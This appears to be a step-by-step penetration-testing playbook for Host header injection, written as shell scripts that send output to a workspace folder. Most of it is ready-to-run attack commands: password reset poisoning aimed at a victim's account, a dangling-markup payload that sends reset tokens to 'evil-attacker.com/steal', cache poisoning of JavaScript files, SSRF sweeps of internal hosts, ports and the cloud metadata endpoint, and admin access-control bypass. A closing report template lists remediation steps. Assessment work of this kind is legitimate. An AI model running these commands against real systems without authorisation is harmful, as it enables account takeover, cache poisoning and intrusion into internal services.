# Host Header Injection Attacks

## Overview
Host header injection exploits applications that implicitly trust the HTTP Host header for generating URLs, routing requests, or enforcing access controls. When an application uses the Host header to construct password reset links, cache keys, or internal routing decisions without validation, attackers can poison password resets, perform web cache poisoning, trigger SSRF, or bypass virtual host restrictions. This playbook covers systematic testing of Host header attacks across multiple exploitation scenarios.

## Prerequisites

```bash
# Tools and setup needed
curl --version
httpx -version
ffuf -V
nuclei -version
python3 --version
pip install requests
```

---

## Phase 1: Detect Host Header Reflection

```bash
# Test if the application reflects or uses the Host header in responses

# Basic Host header override
curl -s "https://TARGET/" \
  -H "Host: evil.com" | \
  grep -i "evil.com" | tee /workspace/output/TARGET_host_reflection.txt

# X-Forwarded-Host override (commonly supported by reverse proxies)
curl -s "https://TARGET/" \
  -H "X-Forwarded-Host: evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt

# X-Host header
curl -s "https://TARGET/" \
  -H "X-Host: evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt

# Forwarded header (RFC 7239)
curl -s "https://TARGET/" \
  -H "Forwarded: host=evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt

# Test multiple host header variations
HEADERS=(
  "Host: evil.com"
  "X-Forwarded-Host: evil.com"
  "X-Host: evil.com"
  "X-Forwarded-Server: evil.com"
  "X-HTTP-Host-Override: evil.com"
  "X-Original-URL: /evil"
  "X-Rewrite-URL: /evil"
  "Forwarded: host=evil.com"
)

for hdr in "${HEADERS[@]}"; do
  RESP=$(curl -s "https://TARGET/" -H "$hdr")
  if echo "$RESP" | grep -qi "evil.com\|/evil"; then
    echo "REFLECTED via: $hdr" | tee -a /workspace/output/TARGET_host_reflection.txt
  fi
done

# Check response headers for Host reflection
curl -s -I "https://TARGET/" -H "Host: evil.com" | \
  grep -i "location\|link\|content-location" | \
  tee -a /workspace/output/TARGET_host_reflection.txt

# Double Host header (some parsers use the second)
curl -s "https://TARGET/" \
  -H "Host: TARGET" \
  -H "Host: evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt

# Host with port number override
curl -s "https://TARGET/" \
  -H "Host: TARGET:@evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt

# Host with absolute URL in request line
curl -s --request-target "https://TARGET/" "https://TARGET/" \
  -H "Host: evil.com" | \
  grep -i "evil.com" | tee -a /workspace/output/TARGET_host_reflection.txt
```

---

## Phase 2: Password Reset Poisoning

```bash
# If the application uses Host header to build password reset URLs,
# an attacker can redirect the reset link to their controlled domain

# Normal password reset flow (baseline)
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' | \
  tee /workspace/output/TARGET_host_reset_baseline.txt

# Poisoned password reset — Host header override
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "Host: evil-attacker.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' | \
  tee /workspace/output/TARGET_host_reset_poisoned.txt

# X-Forwarded-Host poisoning
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "X-Forwarded-Host: evil-attacker.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' | \
  tee -a /workspace/output/TARGET_host_reset_poisoned.txt

# Host header with port manipulation
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "Host: TARGET.evil-attacker.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' | \
  tee -a /workspace/output/TARGET_host_reset_poisoned.txt

# Dangling markup injection via Host header
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "Host: TARGET'><img src='//evil-attacker.com/steal?" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' | \
  tee -a /workspace/output/TARGET_host_reset_poisoned.txt

# If you control a test email, request reset for your own account
# and check what domain the reset link points to
curl -s -X POST "https://TARGET/api/forgot-password" \
  -H "Host: evil-attacker.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"your-test-account@target.com"}'
echo "[*] Check email for test-account — verify if reset link domain changed to evil-attacker.com"
echo "[*] The victim clicks the link, sending the reset token to attacker's server" | \
  tee -a /workspace/output/TARGET_host_reset_poisoned.txt
```

---

## Phase 3: Web Cache Poisoning via Host Header

```bash
# If a caching layer (CDN/Varnish/Nginx) caches responses keyed on URL
# but the application uses Host header in response body, we can poison the cache

# Step 1: Check for caching headers
curl -s -I "https://TARGET/" | \
  grep -iE "cache-control|x-cache|age|cf-cache|x-varnish|via|cdn" | \
  tee /workspace/output/TARGET_host_cache_headers.txt

# Step 2: Send poisoned request
curl -s "https://TARGET/" \
  -H "X-Forwarded-Host: evil-attacker.com" \
  -o /dev/null -w "%{http_code}"

# Step 3: Check if subsequent clean request gets poisoned response
curl -s "https://TARGET/" | grep -i "evil-attacker.com" | \
  tee /workspace/output/TARGET_host_cache_poison.txt

# Repeat with cache buster to test systematically
BUSTER="$(date +%s)"
curl -s "https://TARGET/?cb=$BUSTER" \
  -H "X-Forwarded-Host: evil-attacker.com" -o /dev/null

sleep 2

curl -s "https://TARGET/?cb=$BUSTER" | \
  grep -i "evil-attacker.com" | \
  tee -a /workspace/output/TARGET_host_cache_poison.txt

# Test JavaScript resource poisoning (cache script src)
curl -s "https://TARGET/static/app.js" \
  -H "X-Forwarded-Host: evil-attacker.com" -o /dev/null
sleep 2
curl -s "https://TARGET/static/app.js" | head -5 | \
  tee -a /workspace/output/TARGET_host_cache_poison.txt

# Multiple header combinations for cache poisoning
for hdr in "X-Forwarded-Host" "X-Host" "X-Forwarded-Server" "X-Original-Host"; do
  BUSTER="$(date +%s)_${hdr}"
  curl -s "https://TARGET/?cb=$BUSTER" -H "${hdr}: evil-attacker.com" -o /dev/null
  sleep 1
  RESP=$(curl -s "https://TARGET/?cb=$BUSTER")
  if echo "$RESP" | grep -qi "evil-attacker.com"; then
    echo "CACHE POISONED via: $hdr" | tee -a /workspace/output/TARGET_host_cache_poison.txt
  fi
done
```

---

## Phase 4: SSRF via Host Header Manipulation

```bash
# Some applications use the Host header to make internal requests

# Internal service access via Host header
curl -s "https://TARGET/" \
  -H "Host: localhost" | \
  tee /workspace/output/TARGET_host_ssrf.txt

curl -s "https://TARGET/" \
  -H "Host: 127.0.0.1" | \
  tee -a /workspace/output/TARGET_host_ssrf.txt

# Internal network scanning via Host header
for ip in 127.0.0.1 10.0.0.1 192.168.1.1 172.16.0.1 169.254.169.254; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET/" -H "Host: $ip" --connect-to "::TARGET:")
  echo "Host: $ip -> $STATUS" | tee -a /workspace/output/TARGET_host_ssrf.txt
done

# AWS metadata endpoint via Host header
curl -s "https://TARGET/" \
  -H "Host: 169.254.169.254" \
  -H "X-Forwarded-Host: 169.254.169.254" --connect-to "::TARGET:" | \
  tee -a /workspace/output/TARGET_host_ssrf.txt

# Internal service enumeration
INTERNAL_HOSTS=("admin.internal" "api.internal" "db.internal" "redis.internal" "elasticsearch.internal" "jenkins.internal" "grafana.internal")
for host in "${INTERNAL_HOSTS[@]}"; do
  RESP=$(curl -s "https://TARGET/" -H "Host: $host" --connect-to "::TARGET:")
  TITLE=$(echo "$RESP" | grep -oP '<title>\K[^<]+' | head -1)
  if [ -n "$TITLE" ]; then
    echo "Host: $host -> Title: $TITLE" | tee -a /workspace/output/TARGET_host_ssrf.txt
  fi
done

# Port scanning via Host header
for port in 80 443 8080 8443 3000 5000 8000 9200 6379 27017; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET/" \
    -H "Host: localhost:$port" --connect-to "::TARGET:" -m 5)
  echo "Host: localhost:$port -> $STATUS" | tee -a /workspace/output/TARGET_host_ssrf.txt
done
```

---

## Phase 5: Routing-Based Attacks & Virtual Host Bypass

```bash
# Discover hidden virtual hosts on the same server

# Brute-force virtual hosts
ffuf -u "https://TARGET/" \
  -H "Host: FUZZ.TARGET" \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs $(curl -s "https://TARGET/" | wc -c) \
  -o /workspace/output/TARGET_host_vhosts.json

# Test for admin virtual hosts
ADMIN_HOSTS=("admin" "internal" "staging" "dev" "test" "api-internal" "management" "monitor" "status" "debug" "backend")
for vhost in "${ADMIN_HOSTS[@]}"; do
  RESP=$(curl -s "https://TARGET/" -H "Host: ${vhost}.TARGET")
  SIZE=$(echo "$RESP" | wc -c)
  TITLE=$(echo "$RESP" | grep -oP '<title>\K[^<]+' | head -1)
  echo "vhost ${vhost}.TARGET -> size=$SIZE title='$TITLE'" | \
    tee -a /workspace/output/TARGET_host_vhost_enum.txt
done

# Bypass IP-based access controls via Host header
# Some apps restrict to specific Host values — test with X-Forwarded-For combo
curl -s "https://TARGET/admin" \
  -H "Host: localhost" \
  -H "X-Forwarded-For: 127.0.0.1" | \
  tee /workspace/output/TARGET_host_acl_bypass.txt

curl -s "https://TARGET/admin" \
  -H "Host: 127.0.0.1" \
  -H "X-Real-IP: 127.0.0.1" \
  -H "X-Forwarded-For: 127.0.0.1" | \
  tee -a /workspace/output/TARGET_host_acl_bypass.txt

# Absolute URL with different Host
curl -s -X GET "https://TARGET/admin" \
  -H "Host: allowed-internal-host.target.com" | \
  tee -a /workspace/output/TARGET_host_acl_bypass.txt
```

---

## Phase 6: Automated Scanning & Nuclei

```bash
# Nuclei scan for Host header injection
nuclei -u "https://TARGET" \
  -t /root/nuclei-templates/http/vulnerabilities/generic/host-header-injection.yaml \
  -o /workspace/output/TARGET_nuclei_host.txt

# Broader nuclei scan
nuclei -u "https://TARGET" \
  -tags host-header \
  -o /workspace/output/TARGET_nuclei_host_all.txt

# Custom check: iterate all pages and test for Host reflection
curl -s "https://TARGET/sitemap.xml" | grep -oP '<loc>\K[^<]+' | while read url; do
  PATH_PART=$(echo "$url" | sed "s|https://TARGET||")
  RESP=$(curl -s "https://TARGET$PATH_PART" -H "X-Forwarded-Host: host-inject-test.evil.com")
  if echo "$RESP" | grep -qi "host-inject-test.evil.com"; then
    echo "REFLECTED: $PATH_PART" | tee -a /workspace/output/TARGET_host_reflected_pages.txt
  fi
done

# Summary of findings
echo "=== Host Header Injection Summary ===" > /workspace/output/TARGET_host_summary.txt
echo "Reflection:" >> /workspace/output/TARGET_host_summary.txt
cat /workspace/output/TARGET_host_reflection.txt 2>/dev/null >> /workspace/output/TARGET_host_summary.txt
echo "Password Reset Poisoning:" >> /workspace/output/TARGET_host_summary.txt
cat /workspace/output/TARGET_host_reset_poisoned.txt 2>/dev/null >> /workspace/output/TARGET_host_summary.txt
echo "Cache Poisoning:" >> /workspace/output/TARGET_host_summary.txt
cat /workspace/output/TARGET_host_cache_poison.txt 2>/dev/null >> /workspace/output/TARGET_host_summary.txt
echo "SSRF:" >> /workspace/output/TARGET_host_summary.txt
cat /workspace/output/TARGET_host_ssrf.txt 2>/dev/null >> /workspace/output/TARGET_host_summary.txt
cat /workspace/output/TARGET_host_summary.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Host Header Injection
Severity: High
Attack Vector: <Password Reset Poisoning / Cache Poisoning / SSRF / ACL Bypass>
Injection Header: <Host / X-Forwarded-Host / X-Host / Forwarded>
Evidence:
  - /workspace/output/TARGET_host_reflection.txt (header reflection proof)
  - /workspace/output/TARGET_host_reset_poisoned.txt (password reset poisoning)
  - /workspace/output/TARGET_host_cache_poison.txt (cache poisoning evidence)
  - /workspace/output/TARGET_host_ssrf.txt (SSRF via Host manipulation)
  - /workspace/output/TARGET_host_acl_bypass.txt (access control bypass)
Impact:
  - Account takeover via poisoned password reset links
  - Cache poisoning serving malicious content to all users
  - SSRF accessing internal services and metadata endpoints
  - Bypass of IP/host-based access controls
Remediation:
  - Never use the Host header to build URLs — use server-side configuration
  - Validate the Host header against an allowlist of expected values
  - Configure the web server to reject requests with unexpected Host headers
  - Set absolute URLs in password reset emails from application config
  - Use framework-level settings for trusted host/proxy headers
```
